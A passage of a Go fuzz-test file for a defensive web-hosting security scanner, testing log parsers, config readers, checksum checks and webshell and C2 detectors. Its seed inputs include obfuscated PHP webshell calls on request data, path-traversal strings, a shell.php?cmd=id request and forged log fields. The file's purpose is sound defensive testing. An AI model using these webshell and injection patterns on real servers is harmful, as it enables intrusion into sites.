	f.Add("wordfence-waf.php", "/home/alice/public_html/.htaccess")
	f.Add("none", "/var/www/html/.htaccess")
	f.Add("", "")
	f.Fuzz(func(t *testing.T, target, htaccessPath string) {
		got := autoPrependTargetSuspicious(target, htaccessPath)
		if got != autoPrependTargetSuspicious(target, htaccessPath) {
			t.Fatalf("autoPrependTargetSuspicious(%q, %q) is non-deterministic", target, htaccessPath)
		}

		trimmed := strings.Trim(strings.TrimSpace(target), `"'`)
		lower := strings.ToLower(trimmed)
		if lower == "" || lower == "none" {
			return
		}
		clean := strings.ToLower(filepath.Clean(trimmed))
		tree := strings.ToLower(htaccessAccountTree(htaccessPath))
		insideControlledTree := strings.HasPrefix(clean, "/tmp/") ||
			strings.HasPrefix(clean, "/dev/shm/") ||
			strings.HasPrefix(clean, "/var/tmp/") ||
			!autoPrependTargetIsKnownPrelude(lower) && (strings.HasPrefix(clean, "/home/") ||
				(tree != "" && strings.HasPrefix(clean, tree+"/")))
		if insideControlledTree && !got {
			t.Fatalf("normalized controlled target %q from %q was treated as safe", clean, target)
		}
	})
}

func FuzzWordPressCoreChecksumLine(f *testing.F) {
	f.Add("Warning: File doesn't verify against checksum: wp-includes/version.php")
	f.Add("Warning: wp-admin/admin.php doesn't verify against checksum.")
	f.Add("Error: WordPress installation doesn't verify against checksums.")
	f.Add("Warning: File doesn't verify against checksum: ../../etc/passwd")
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		rel := wpChecksumModifiedCoreFile(line)
		if rel != wpChecksumModifiedCoreFile(line) {
			t.Fatalf("wpChecksumModifiedCoreFile(%q) is non-deterministic", line)
		}
		if rel == "" {
			return
		}

		const install = "/home/alice/public_html"
		path := wpCoreFilePathWithin(install, rel)
		if path == "" {
			return
		}
		within, err := filepath.Rel(install, path)
		if err != nil || within == ".." || strings.HasPrefix(within, "../") {
			t.Fatalf("reported path %q escaped install %q as %q", rel, install, path)
		}
	})
}

// decodeBase64Body reads attacker-written spool bodies. It must not panic on
// arbitrary input, and a top-level base64 body with stray spaces must decode
// back to the original text so phishing checks see it.
func FuzzDecodeBase64Body(f *testing.F) {
	f.Add([]byte("Content-Type: text/html\nContent-Transfer-Encoding: base64\n\nPGh0bWw+"), "message/rfc822")
	f.Add([]byte("--b\nContent-Transfer-Encoding: base64\n\nPGh0bWw+\n--b--\n"), `multipart/digest; x; boundary="b`)
	f.Add([]byte("1aBcDe-000001-11-D\n--b\nContent-Transfer-Encoding: base64\n\nPGh0bWw+\n--b--\n"), "please verify")
	f.Add([]byte("--\n\n--\ncontent-transfer-encoding:base64\n"), "")
	f.Add([]byte(""), "x")

	f.Fuzz(func(t *testing.T, raw []byte, text string) {
		_, _ = decodeBase64Body(raw, []string{`multipart/mixed; boundary="b"`}, "")
		_, _ = decodeBase64Body(raw, []string{"text/html"}, "base64")
		_, _ = decodeBase64Body(raw, []string{text}, text)

		wrapped := strings.ReplaceAll(base64Wrap(text), "\n", " \n ")
		got, _ := decodeBase64Body([]byte(wrapped+"\n"), []string{"text/html"}, "base64")
		if got != text {
			t.Fatalf("decoded %q, want %q", got, text)
		}
		multipart := "--b\nContent-Transfer-Encoding:\n\tbase64\n\n--" + wrapped + "\n--b--\n"
		got, _ = decodeBase64Body([]byte(multipart), []string{`multipart/mixed; boundary="b"`}, "")
		if got != text {
			t.Fatalf("decoded multipart %q, want %q", got, text)
		}
	})
}

func FuzzLegacyBlockSpend(f *testing.F) {
	for _, body := range []string{`null`, `{}`, `{"blocks_this_hour":0,"hour_key":""}`, `{"blocks_this_hour":4,"blocks_this_hour":0,"hour_key":""}`} {
		f.Add(body)
	}
	f.Fuzz(func(t *testing.T, body string) {
		dir := writeLegacyState(t, body)
		spend, err := LegacyBlockSpend(dir, time.Unix(1_800_000_000, 0))
		if err != nil {
			return
		}
		if spend.Unknown || (spend.Units > 0 && spend.At.IsZero()) {
			t.Fatalf("accepted incomplete spend: %+v", spend)
		}
		for _, damaged := range []string{"null", "{}"} {
			if body == damaged {
				t.Fatal("accepted missing pacing history")
			}
		}
	})
}

// A raw name may contain complete fake fields and angle brackets. It must
// remain one account name and cannot supply the connection's address.
func FuzzDovecotRemoteIPLoginName(f *testing.F) {
	for _, s := range []string{"a@example.com", "x, rip=198.51.100.7, y", "rip=198.51.100.7>", ">, rip=198.51.100.7, lip=", "x\trip=198.51.100.7", "x>, session=<Forged>", "x, session=<Forged"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, user string) {
		for _, address := range []string{"203.0.113.50", "2001:db8::50", "::ffff:203.0.113.50", ""} {
			line := "dovecot: imap-login: Aborted login (auth failed): user=<" + user + ">, method=PLAIN"
			if address != "" {
				line += ", rip=" + address
			}
			line += ", lip=192.0.2.1, session=<Real>"
			want := address
			if address == "::ffff:203.0.113.50" {
				want = "203.0.113.50"
			}
			if got := DovecotRemoteIP(line); got != want {
				t.Fatalf("name %q: address %q, want %q", user, got, want)
			}
			if got, _ := DovecotLoginFields(line); got != user {
				t.Fatalf("name %q changed to %q", user, got)
			}
		}
	})
}

// The cPanel scan dates a record only by the time cpsrvd wrote. Whatever user
// a client chose, an accepted time is the server's and a rejection is zero.
// A user without a bracket cannot hold a second timestamp, so it is accepted.
func FuzzCpanelAccessLogTimeUserField(f *testing.F) {
	server := time.Date(2026, 11, 8, 12, 0, 0, 0, time.UTC)
	line := func(user string) string {
		return `203.0.113.9 - ` + user + ` [` + server.Format("01/02/2006:15:04:05") +
			` -0000] "GET /execute/Themes/list HTTP/1.1" 401 0 "https://example.com:2083/" "Mozilla/5.0" "-" "-" 2083`
	}
	if got, ok := CPanelAccessLogTime(line("-")); !ok || !got.Equal(server) {
		f.Fatalf("control: time %v (%v), want %v", got, ok, server)
	}
	for _, user := range []string{
		"-", "a [b] c", `x "y`, "user name", "2001:db8::1", "[2001:db8::1]:443", "198.51.100.7",
		`x [11/09/2026:12:00:00 -0000] "y`,
		`x [11/09/2026:12:00:00 -0000] "GET / HTTP/1.1" 401 0 "-" "-" "-" "-" 2083 y`,
		`[11/09/2026:12:00:00 -0000] "GET / HTTP/1.1" 401 0`,
		`x[11/09/2026:12:00:00 -0000]` + "\t" + `"y`,
		`x [13/99/2026:99:99:99 +9999] "y`,
		"x [11/09/2026:12:00:00 -0000] y",
	} {
		f.Add(user)
	}
	f.Fuzz(func(t *testing.T, user string) {
		if user == "" || strings.ContainsAny(user, "\r\n") {
			t.Skip("cpsrvd writes a nonempty user on one line")
		}
		got, ok := CPanelAccessLogTime(line(user))
		switch {
		case ok && !got.Equal(server):
			t.Fatalf("user %q dated the record %v, want the server time %v", user, got, server)
		case !ok && !got.IsZero():
			t.Fatalf("user %q: rejected with time %v, want zero", user, got)
		case !ok && !strings.Contains(user, "["):
			t.Fatalf("user %q holds no bracket but the record was rejected", user)
		}
	})
}

// A domlog finding is read as the HTTP peer only when no forwarded header
// supplied its address for any record it counted, whatever the user, UA or
// header text; a trusted proxy's header selection never supplies the kind,
// even when it names the proxy itself. A direct peer with no forwarded record
// keeps its kind.
func FuzzDomlogAttributionSource(f *testing.F) {
	for _, seed := range [][3]string{
		{"-", "Mozilla/5.0", "203.0.113.81"},
		{"-", "Mozilla/5.0", "192.0.2.10"},
		{"a [b] c", `x" "203.0.113.80`, "203.0.113.80"},
		{"-", "Mozilla/5.0", "198.51.100.1, 203.0.113.80"},
		{"-", "-", "not-an-address"},
		{"-", "-", ""},
		{`x [09/Nov/2026:12:01:00 +0000] "y`, "curl/8.0", "::ffff:192.0.2.10"},
		{`x [09/Nov/2099:12:01:00 +0000] "POST /xmlrpc.php HTTP/1.1" 200 100 "-" "-" "`, "Mozilla/5.0", "203.0.113.80"},
		{"-", "Mozilla/5.0", "2001:db8::80"},
		{"-", "Mozilla/5.0", "203.0.113.80," + strings.TrimSuffix(strings.Repeat("192.0.2.10,", 24), ",")},
		{"-", "Mozilla/5.0", "203.0.113.80" + strings.Repeat(" ", 257)},
		{"-", "Mozilla/5.0", strings.Repeat("198.51.100.7,", 32) + "203.0.113.80"},
		{"-", "Mozilla/5.0", strings.Repeat("::,", 32) + "203.0.113.80"},
		{"-", "Mozilla/5.0", "203.0.113.80, bogus, 192.0.2.10"},
	} {
		f.Add(seed[0], seed[1], seed[2])
	}
	cfg := &config.Config{}
	cfg.WebServer.TrustedProxies = []string{"192.0.2.10"}
	cfg.Thresholds.XMLRPCThreshold = 3
	quote := strings.NewReplacer(`\`, `\\`, `"`, `\"`)
	f.Fuzz(func(t *testing.T, user, ua, xff string) {
		if user == "" || strings.ContainsAny(user+ua+xff, "\r\n") {
			return // Access logs escape physical line breaks.
		}
		stats := newDomlogStatsAt(time.Date(2026, 11, 9, 12, 5, 0, 0, time.UTC))
		forwarded := map[string]bool{}
		for i, peer := range []string{"192.0.2.10", "203.0.113.80", "192.0.2.10", "203.0.113.80", "192.0.2.10", "203.0.113.80"} {
			// Access logs escape quotes and backslashes in the remote user
			// too, so client text cannot become a second request header.
			line := fmt.Sprintf(`%s - %s [09/Nov/2026:12:01:%02d +0000] "POST /xmlrpc.php HTTP/1.1" 200 100 "-" "%s" "%s"`,
				peer, quote.Replace(user), i, quote.Replace(ua), quote.Replace(xff))
			rec, ok := parseAccessLogRecord(line)
			if !ok || !rec.Time.Equal(domlogTestTime(i)) || rec.Method != "POST" || rec.URI != "/xmlrpc.php" {
				t.Fatalf("log-escaped user %q changed request framing: ok=%v record=%+v", user, ok, rec)
			}
			rec.ref = syslogRecord{text: line, offset: int64(i) * 1000, stream: "f:1:2"}
			// A forwarded client must fit with its entire right suffix in
			// the log's retained field. Use positions in the original input,
			// independently of the parser and resolver under test.
			if peer == "192.0.2.10" {
				hops := strings.Split(xff, ",")
				offset := len(xff)
				for k := len(hops) - 1; k >= 0; k-- {
					offset -= len(hops[k])
					trimmed := strings.TrimLeftFunc(hops[k], unicode.IsSpace)
					start := offset + len(hops[k]) - len(trimmed)
					if len(xff)-start > 256 {
						break
					}
					hop, err := netip.ParseAddr(strings.TrimSpace(hops[k]))
					if err != nil || hop.Zone() != "" {
						break
					}
					if hop = hop.Unmap(); hop.String() != "192.0.2.10" {
						if !hop.IsLoopback() && !hop.IsUnspecified() {
							forwarded[hop.String()] = true
						}
						break
					}
					offset-- // Comma before the next token to the left.
				}
			}
			stats.scan(rec, cfg, nopBotClassifier{})
		}
		wantCounts := map[string]int{"203.0.113.80": 3}
		for ip := range forwarded {
			wantCounts[ip] += 3
		}
		if len(stats.xmlrpc) != len(wantCounts) {
			t.Fatalf("xff %q: counted %v, want %v", xff, stats.xmlrpc, wantCounts)
		}
		for ip, want := range wantCounts {
			if got := stats.xmlrpc[ip]; got != want {
				t.Fatalf("xff %q: counted %d for %s, want %d", xff, got, ip, want)
			}
		}
		direct := 0
		for _, finding := range stats.emitLegacy(cfg) {
			if finding.Check != "xmlrpc_abuse" {
				continue
			}
			if forwarded[finding.SourceIP] && finding.Attribution != admission.AttributionTrustedHTTPChain {
				t.Fatalf("user %q ua %q xff %q: %s counted a forwarded record but read as %s", user, ua, xff, finding.SourceIP, finding.Attribution)
			}
			if finding.Attribution == admission.AttributionTrustedHTTPChain && !forwarded[finding.SourceIP] {
				t.Fatalf("user %q ua %q xff %q: %s read as a chain client the header does not name", user, ua, xff, finding.SourceIP)
			}
			if finding.SourceIP == "192.0.2.10" {
				t.Fatalf("user %q ua %q xff %q: the trusted proxy's requests were counted against it", user, ua, xff)
			}
			if finding.SourceIP == "203.0.113.80" && !forwarded["203.0.113.80"] {
				if finding.Attribution != admission.AttributionHTTPPeer || finding.Observation == (alert.Observation{}) {
					t.Fatalf("user %q ua %q xff %q: the direct peer lost its kind or record: %+v", user, ua, xff, finding)
				}
				direct++
			}
		}
		if stats.xmlrpc["203.0.113.80"] >= 3 && !forwarded["203.0.113.80"] && direct != 1 {
			t.Fatalf("user %q ua %q xff %q: direct peer counted %d but emitted %d findings", user, ua, xff, stats.xmlrpc["203.0.113.80"], direct)
		}
	})
}

func FuzzKnownProxyPeerAddressBoundary(f *testing.F) {
	for _, raw := range []string{
		"198.51.100.7", "::ffff:198.51.100.7", "2001:db8:1::5",
		"2001:db8:1::5%eth0", "::ffff:198.51.100.7%eth0",
		"[2001:db8:1::5]:443", "198.51.100.7, 203.0.113.9", "",
	} {
		f.Add(raw)
	}
	f.Fuzz(func(t *testing.T, raw string) { checkKnownProxyAddressBoundary(t, raw) })
}

// An nginx file never panics the reader, and the same text commented out
// yields no directive, so text inside a comment never configures realip.
func FuzzNginxDirectives(f *testing.F) {
	for _, seed := range []string{
		"set_real_ip_from 192.0.2.0/24;\nreal_ip_header CF-Connecting-IP;",
		"http { include conf.d/*.conf; }",
		"log_format x '$remote_addr \\' set_real_ip_from;';",
		"\"unterminated",
		"}}}{{{;;;",
		"log_format peer foo#bar; set_real_ip_from 192.0.2.0/24;",
		"a esc\\ aped ${host} \"q\\\"q\";",
		`if ($a = "b") { include realip.conf; }`,
		"http {\n server {\n location /a { root /x; }\n }\n}\nlog_format x\\\n 'a';",
		"server { location ~ \"{\" { alias /y; } } # }",
		`http { "" { a; } }`,
		`http { map $a $b { "" close; } }`,
		`http { types { '' txt; } }`,
		"http { server { root /unfinished }\n server { listen 80; } }",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, text string) {
		got, complete := parseNginxDirectives(text, "nginx.conf")
		lines := strings.Count(text, "\n") + 1
		for _, d := range got {
			dataEntry := d.Context == "types" || d.Context == "map" && len(d.Args) == 1
			if d.Name == "" && (d.Block || !dataEntry) {
				t.Fatalf("unexpected empty name on %+v from %q", d, text)
			}
			if d.File != "nginx.conf" || d.Line < 1 || d.Line > lines {
				t.Fatalf("directive %+v from %q", d, text)
			}
		}
		if v := nginxAncestryViolation(got, !complete); v != "" {
			t.Fatalf("%s from %q", v, text)
		}
		quoted := `log_format x "` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(text) + `";`
		if got, ok := parseNginxDirectives(quoted, "nginx.conf"); !ok || len(got) != 1 || got[0].Name != "log_format" || len(got[0].Args) != 2 || got[0].Args[1] != text {
			t.Fatalf("quoted text %q yields %+v (complete %v)", text, got, ok)
		}
		commented := "#" + strings.NewReplacer("\n", " ", "\r", " ").Replace(text)
		if got, ok := parseNginxDirectives(commented, "nginx.conf"); len(got) != 0 || !ok {
			t.Fatalf("commented text %q yields %+v (complete %v)", commented, got, ok)
		}
	})
}

// Escaping glob metacharacters must match the literal filename, regardless
// of whether the unescaped text forms a valid shell bracket expression.
func FuzzWebConfigGlob(f *testing.F) {
	for _, name := range []string{"remoteip.conf", "[!a].conf", "]-a.conf", "[[:alpha:]].conf", `.hidden`, `back\slash`} {
		f.Add(name)
	}
	f.Fuzz(func(t *testing.T, name string) {
		if strings.ContainsAny(name, "/\x00") {
			return
		}
		pattern := strings.NewReplacer(`\`, `\\`, "*", `\*`, "?", `\?`, "[", `\[`).Replace(name)
		if matched, err := matchWebConfigGlob(pattern, name); err != nil || !matched {
			t.Fatalf("literal pattern %q did not match %q: %v", pattern, name, err)
		}
		if matched, err := matchWebConfigGlob(name, "remoteip.conf"); err != nil && matched {
			t.Fatalf("invalid pattern %q matched", name)
		}
	})
}

func FuzzProcParentAndTTY(f *testing.F) {
	f.Add("worker", int32(700), int32(0))
	f.Add("a (b) c)\n", int32(1), int32(34816))
	f.Fuzz(func(t *testing.T, comm string, parent, tty int32) {
		data := []byte(fmt.Sprintf("701 (%s) S %d 0 0 %d", comm, parent, tty))
		withMockOS(t, &mockOS{readFile: func(string) ([]byte, error) { return data, nil }})
		gotParent, gotTTY, ok := procParentAndTTY("701")
		if !ok || gotParent != int(parent) || gotTTY != int(tty) {
			t.Fatalf("command name changed process ancestry: parent=%d tty=%d ok=%v", gotParent, gotTTY, ok)
		}
	})
}

func FuzzWholeFilePHPProof(f *testing.F) {
	for _, seed := range []string{wholeFileShell, "<?php // comment ?>", "<?php # comment ?>", "<?php\v;", "<?php\f;", "\v", "<?php ?>?>", "<? echo 'site'; ?>", "<?php echo <<<PAGE\n?>\nPAGE;", "<?php /* unfinished"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, content string) {
		if cleanLeavesNothing(content) && !phpWithoutOutput(content) {
			t.Fatal("content judged empty although it sends output")
		}
		if cleanLeavesNothing("site output"+content) || phpWithoutOutput("site output"+content) {
			t.Fatal("literal output was discarded")
		}
	})
}

// FuzzC2SocketDestination varies the inode field and the executable a
// listed connection's process names. The target stays the kernel row's
// remote address, only a positive decimal inode names an observation, and
// process text never adds a line to the finding.
func FuzzC2SocketDestination(f *testing.F) {
	for _, seed := range [][2]string{
		{"12345", "/usr/bin/x"}, {"0", "/x"}, {"+12345", "/x"}, {"-1", "/x"},
		{"18446744073709551616", "/x"}, {"", "/x"}, {"12a45", "/x"},
		{"12345", "/tmp/.x/beacon\nforged"}, {"12345", "\"quoted\"\r\n"}, {"007", ""},
	} {
		f.Add(seed[0], seed[1])
	}
	cfg := &config.Config{C2Blocklist: []string{"203.0.113.9"}}
	f.Fuzz(func(t *testing.T, inode, exe string) {
		// Keep the row's framing fixed: whitespace would split field 9.
		inode = strings.Map(func(r rune) rune {
			if unicode.IsSpace(r) {
				return 'x'
			}
			return r
		}, inode)
		table := procTCPHeader + "1: 010200C0:C350 097100CB:01BB 01 00000000:00000000 00:00000000 00000000 1001 0 " + inode + "\n"
		withMockOS(t, &mockOS{
			readFile: func(path string) ([]byte, error) {
				switch path {
				case "/proc/net/tcp":
					return []byte(table), nil
				case "/proc/sys/kernel/random/boot_id":
					return []byte("4b5f6e0c-1d2e-4f3a-9b8c-7d6e5f4a3b2c\n"), nil
				}
				return nil, fmt.Errorf("no %s", path)
			},
			glob: func(string) ([]string, error) { return []string{"/proc/4242/fd/3"}, nil },
			readlink: func(path string) (string, error) {
				if path == "/proc/4242/exe" {
					return exe, nil
				}
				return "socket:[" + inode + "]", nil
			},
		})
		var c2 []alert.Finding
		for _, finding := range CheckOutboundConnections(t.Context(), cfg, nil) {
			if finding.Check == "c2_connection" {
				c2 = append(c2, finding)
			}
		}
		if len(c2) != 1 || c2[0].SourceIP != "203.0.113.9" {
			t.Fatalf("findings %+v, want one naming the kernel row's remote address", c2)
		}
		n, err := strconv.ParseUint(inode, 10, 64)
		if stamped := c2[0].Observation.Cursor != ""; stamped != (err == nil && n > 0) || (stamped && c2[0].Observation.Cursor != inode) {
			t.Fatalf("inode %q stamped %+v", inode, c2[0].Observation)
		}
		if c2[0].Observation.Cursor != "" {
			st := newTestStore(t)
			first := c2Findings(CheckOutboundConnections(t.Context(), cfg, st))
			again := c2Findings(CheckOutboundConnections(t.Context(), cfg, st))
			if len(first) != 1 || len(again) != 1 || first[0].Observation.Cursor != inode ||
				first[0].Observation.ObservedAt.IsZero() || first[0].Observation != again[0].Observation {
				t.Fatalf("repeated scan changed the observation for inode %q", inode)
			}
		}
		if strings.ContainsAny(c2[0].Details, "\r\n") {
			t.Fatalf("details %q hold a raw line break", c2[0].Details)
		}
	})
}

func FuzzRequestedFile(f *testing.F) {
	const docroot = "/home/alice/public_html"
	flagged := map[string]bool{docroot + "/x/shell.php": true, docroot + "/a/b/index.php": false}
	for _, seed := range []string{"/x/shell.php", "/x/shell.php/anything?cmd=id", "/x/%73hell.php", "/x%2Fshell.php", "/a/b/", "/x/./y/../shell.php", "/x/shell.php%00.jpg", "/x/%zz", "http://example.com/x/shell.php", "/../../etc/passwd", ""} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, uri string) {
		path, ok := requestedFile(docroot, uri, flagged)
		if _, known := flagged[path]; ok != known {
			t.Fatalf("requestedFile(%q) = (%q, %v): not a flagged file", uri, path, ok)
		}
	})
}

func FuzzParseJavaVersion(f *testing.F) {
	for _, seed := range []string{"17.0.13", "21.0.13.1+2-LTS", "27-ea", "26-ea+5", "1.8.0_412-b08", "1.7.0_80", "1.9.0", "17..0", "", "-17", "1234567890.0", "17.0.14-internal+0-adhoc.user.jdk"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, s string) {
		num, feature, _, ok := parseJavaVersion(s)
		if !ok {
			return
		}
		if num == "" || strings.Trim(num, "0123456789.") != "" || strings.Contains(num, "..") {
			t.Fatalf("parseJavaVersion(%q) num %q is not dotted digits", s, num)
		}
		first, _, _ := strings.Cut(num, ".")
		if n, err := strconv.Atoi(first); err != nil || n != feature {
			t.Fatalf("parseJavaVersion(%q) feature %d does not match num %q", s, feature, num)
		}
	})
}

func FuzzParseJavaRelease(f *testing.F) {
	f.Add([]byte("JAVA_VERSION=\"17.0.13\"\nIMPLEMENTOR=\"Eclipse Adoptium\"\n"))
	f.Add([]byte("IMPLEMENTOR=\"Acme\x1b[31m\"\r\nOS_ARCH=amd64\n# JAVA_VERSION=\"9\"\n"))
	f.Add([]byte("JVM_VARIANT=\"\"\nFULL_VERSION=\"1.8.0_511-perf-b33\""))
	f.Fuzz(func(t *testing.T, data []byte) {
		r := parseJavaRelease(data)
		for _, v := range []string{r.JavaVersion, r.RuntimeVersion, r.Implementor, r.ImplementorVersion, r.FullVersion, r.OSArch, r.JVMVariant} {
			if len(v) > jvmReleaseValueMax || !printableASCII([]byte(v)) {
				t.Fatalf("parseJavaRelease kept %q", v)
			}
		}
	})
}

func FuzzJVMEffectiveFlags(f *testing.F) {
	cves, err := loadJVMCVEs(jvmCVEData)
	if err != nil {
		f.Fatal(err)
	}
	f.Add(true, []byte("/opt/jdk/bin/java\x00-XX:-UseBASE64Intrinsics\x00-jar\x00app.jar"), []byte("PATH=/usr/bin\x00JAVA_TOOL_OPTIONS=-XX:UseAVX=2\x00"))
	f.Add(true, []byte("java\x00@/opt/app/jvm.args\x00Main"), []byte("_JAVA_OPTIONS=\"-XX:-UseBASE64Intrinsics\"\x00JAVA_TOOL_OPTIONS_X=1"))
	f.Add(false, []byte("jsvc\x00-XX:UseAVX=two\x00org.example.Daemon"), []byte("JDK_JAVA_OPTIONS=@x\x00=\x00\x00JDK_JAVA_OPTIONS=-XX:UseAVX=0"))
	f.Fuzz(func(t *testing.T, java bool, cmdline, environ []byte) {
		env := parseJVMOptionEnv(environ)
		padded := append(append([]byte{0}, environ...), 0)
		for name, value := range map[string]string{"JAVA_TOOL_OPTIONS": env.ToolOptions, "JDK_JAVA_OPTIONS": env.JDKOptions, "_JAVA_OPTIONS": env.Options} {
			if value != "" && !strings.Contains(string(padded), "\x00"+name+"="+value+"\x00") {
				t.Fatalf("%s = %q is not an entry of that name", name, value)
			}
		}
		launcher := "jsvc"
		if java {
			launcher = "java"
		}
		opts := jvmTokeniseOptions(launcher, strings.Split(string(cmdline), "\x00"), "", env)
		for _, c := range cves {
			if got := jvmEffectiveFlags(opts, c.Workarounds); got.InEffect && got.Unknown != "" {
				t.Fatalf("flag state both in effect and unknown: %+v", got)
			}
		}
	})
}

func FuzzShieldOverrideRanges(f *testing.F) {
	f.Add("php_value auto_prepend_file none\n")
	f.Add("auto_prepend_file = ''\r\n")
	f.Fuzz(func(t *testing.T, body string) {
		for _, path := range []string{".htaccess", ".user.ini"} {
			end := 0
			for _, o := range FindShieldOverrides(path, []byte(body)) {
				if o.start < end || o.end <= o.start || o.end > len(body) || o.Line != 1+strings.Count(body[:o.start], "\n") {
					t.Fatalf("invalid override range %+v", o)
				}
				end = o.end
			}
		}
	})
}

func FuzzHAProxyRequest(f *testing.F) {
	f.Add(`1 2026-12-16T20:00:00Z - edge 1 - - 192.0.2.1:123 [time] web "GET / HTTP/1.1"`)
	f.Add(`198.51.100.7:40112 [16/Dec/2026:20:00:00.123] web app/srv1 0/0/1/2/3 200 5 - - ---- 1/1/0/0/0 0/0 "POST /wp-login.php HTTP/1.1"`)
	f.Add(`2001:db8::7 - - [16/Dec/2026:20:00:00 +0000] "GET / HTTP/1.1" 200 5`)
	f.Add(`Connect from 198.51.100.7:40112 to 192.0.2.1:80 (web/HTTP)`)
	f.Fuzz(func(t *testing.T, message string) {
		client, method, _, ok := HAProxyRequest("2026-12-16T20:00:00Z haproxy[1]: " + message)
		if !ok {
			return
		}
		payload := message
		if strings.HasPrefix(message, "1 ") {
			fields := strings.SplitN(message, " ", 8)
			if len(fields) != 8 || fields[5] != "-" || fields[6] != "-" {
				t.Fatalf("unrecognized envelope %q", message)
			}
			payload = fields[7]
		}
		first, rest, _ := strings.Cut(payload, " ")
		if !strings.HasPrefix(rest, "- - [") {
			first = first[:max(0, strings.LastIndexByte(first, ':'))]
		}
		addr, err := netip.ParseAddr(first)
		if err != nil || addr.Unmap() != client || method == "" {
			t.Fatalf("read %v %q from %q", client, method, message)
		}
	})
}

func FuzzHAProxyWords(f *testing.F) {
	f.Add("accept-proxy")
	f.Add("set-src")
	f.Add(" \t#\\\"'$")
	f.Fuzz(func(t *testing.T, word string) {
		if len(word) > 4096 || strings.IndexByte(word, 0) >= 0 {
			return
		}
		var line strings.Builder
		line.WriteString(`bind :80 "`)
		for _, b := range []byte(word) {
			fmt.Fprintf(&line, `\x%02x`, b)
		}
		line.WriteString(`" # comment`)
		words, ok := haproxyWords(line.String())
		if !ok || len(words) != 3 || words[2].text != word || words[2].env {
			t.Fatalf("decoded %q as %+v", word, words)
		}
	})
}

func FuzzParseAPTPolicy(f *testing.F) {
	f.Add(" 500 http://security.example.com/debian-security stable-security/main amd64 Packages\n     release o=Debian,n=stable-security\n     origin security.example.com",
		"openssl:\n  Installed: 3.0-1\n  Candidate: 3.0-2\n  Version table:\n     3.0-2 500\n        500 http://security.example.com/debian-security stable-security/main amd64 Packages\n *** 3.0-1 100\n        100 /var/lib/dpkg/status")
	f.Add("", "a:\n  Candidate: 2\n     2 500\n        500 elsewhere")
	f.Add("     origin x\n     release a=-security", " *** \n 500 ")
	f.Fuzz(func(t *testing.T, sources, tables string) {
		pending, unrated, answered := parseAPTPolicy(strings.Split(tables, "\n"), parseAPTSources(strings.Split(sources, "\n")))
		total := len(pending)
		for repo, names := range unrated {
			if repo == "" {
				t.Fatal("an update came from a repository without a name")
			}
			total += len(names)
		}
		if total > answered {
			t.Fatalf("%d updates for %d packages", total, answered)
		}
	})
}

func FuzzDNFAdvisoryRow(f *testing.F) {
	f.Add("ALSA-2024:0001 Important/Sec. openssl-libs-1:3.0.7-27.el9.x86_64")
	f.Add("X Unknown/Sec. a-b-c.d-e.noarch")
	f.Add(`[{"type":"security","severity":"Important","nevra":"curl-8.18.0-17.fc44.aarch64"}]`)
	f.Fuzz(func(t *testing.T, line string) {
		ratings, versions, err := advisoryVersions([]string{line}, strings.HasPrefix(strings.TrimSpace(line), "["))
		if err == nil {
			for pkg := range ratings {
				if !validVersion(versions[pkg]) {
					t.Fatalf("invalid advisory version %q", versions[pkg])
				}
			}
		}
		if row := dnfAdvisoryRow.FindStringSubmatch(line); row != nil {
			if pkg := dnfNEVRA.FindStringSubmatch(row[2]); pkg != nil && !strings.HasSuffix(line, pkg[1]+"-"+pkg[2]+"."+pkg[3]) {
				t.Fatalf("package of %q read as %q", line, pkg[1:])
			}
		}
	})
}

func FuzzKernelVersionNewer(f *testing.F) {
	f.Add("5.14.0-611.9.1.el9_7.x86_64", "5.14.0-611.11.1.el9_7.x86_64")
	f.Add("6.12.74+deb13+1-amd64", "6.12.74+deb13-cloud-amd64")
	f.Add("0", "a")
	f.Fuzz(func(t *testing.T, a, b string) {
		for _, release := range []string{a, b} {
			if base, flavour := splitKernelRelease(release); base+flavour != release {
				t.Fatalf("%q split into %q and %q", release, base, flavour)
			}
		}
		if kernelVersionNewer(a, a) || kernelVersionNewer(a, b) && kernelVersionNewer(b, a) {
			t.Fatalf("%q and %q have no order", a, b)
		}
	})
}

// The scan resolves names from attacker-written source, so it must survive any
// bytes and never report one call as more than two independent indicators.
func FuzzPHPIndirectCallIndicators(f *testing.F) {
	for _, src := range []string{
		`$a='ass'.'ert'; $a($_GET['c']);`,
		`$a="\x61${b}{$c}$d"; $a{0}[1]['k'](`,
		`$s=chr(0x73).chr('121').chr(-1).chr(99999999999); $s($_POST);`,
		`$f=''; foreach([115,121,300] as $k => $c) $f.=chr($c); $f($_REQUEST);`,
		"$d='115121115116101109'; $x=<<<A\n$d\nA;\n('a'.('b'))($_COOKIE)",
		`$a="`, `$a[`, `chr(`, `('`, `$`, `\`, "",
	} {
		f.Add(src)
	}
	f.Fuzz(func(t *testing.T, src string) {
		got := phpIndirectCallIndicators("<?php " + src)
		if len(got) > 2 {
			t.Fatalf("one mechanism reported %d indicators: %v", len(got), got)
		}
		if again := phpIndirectCallIndicators("<?php " + src); strings.Join(again, "|") != strings.Join(got, "|") {
			t.Fatalf("results differ between runs: %v and %v", got, again)
		}
	})
}

func FuzzFindingFields(f *testing.F) {
	f.Add("connections from 192.0.2.0/24", "192.0.2.1:1234")
	f.Add("Account: other\nName: changed", "")
	f.Add("/home/bob/site.php", "")
	f.Fuzz(func(t *testing.T, text, source string) {
		finding := alert.Finding{Message: text, Details: text, SourceIP: source, TenantID: "alice"}
		if path := extractWPConfigPath("File: /home/alice/wp-config.php - " + text); path != "/home/alice/wp-config.php" {
			t.Fatalf("detail changed path %q", path)
		}
		if category := extractCategory("Category: sample\n" + text); category != "sample" {
			t.Fatalf("category changed to %q", category)
		}
		if got := extractAccountFromFinding(finding); got != "alice" {
			t.Fatalf("account %q", got)
		}
		unstructured := alert.Finding{Message: text}
		if name := extractAccountFromFindingAt(unstructured, func() []string { return []string{"/home"} }); name != "" && !strings.Contains(text, "/home/"+name+"/") {
			t.Fatal("attributed an account absent from the message")
		}
		if got := ExtractIPFromFinding(finding); got != "" {
			if _, err := netip.ParseAddr(got); err != nil || source == "" {
				t.Fatalf("address %q from %q", got, source)
			}
		}
		if cidr := extractCIDRFromFinding(finding); cidr != "" {
			if _, err := netip.ParsePrefix(cidr); err != nil {
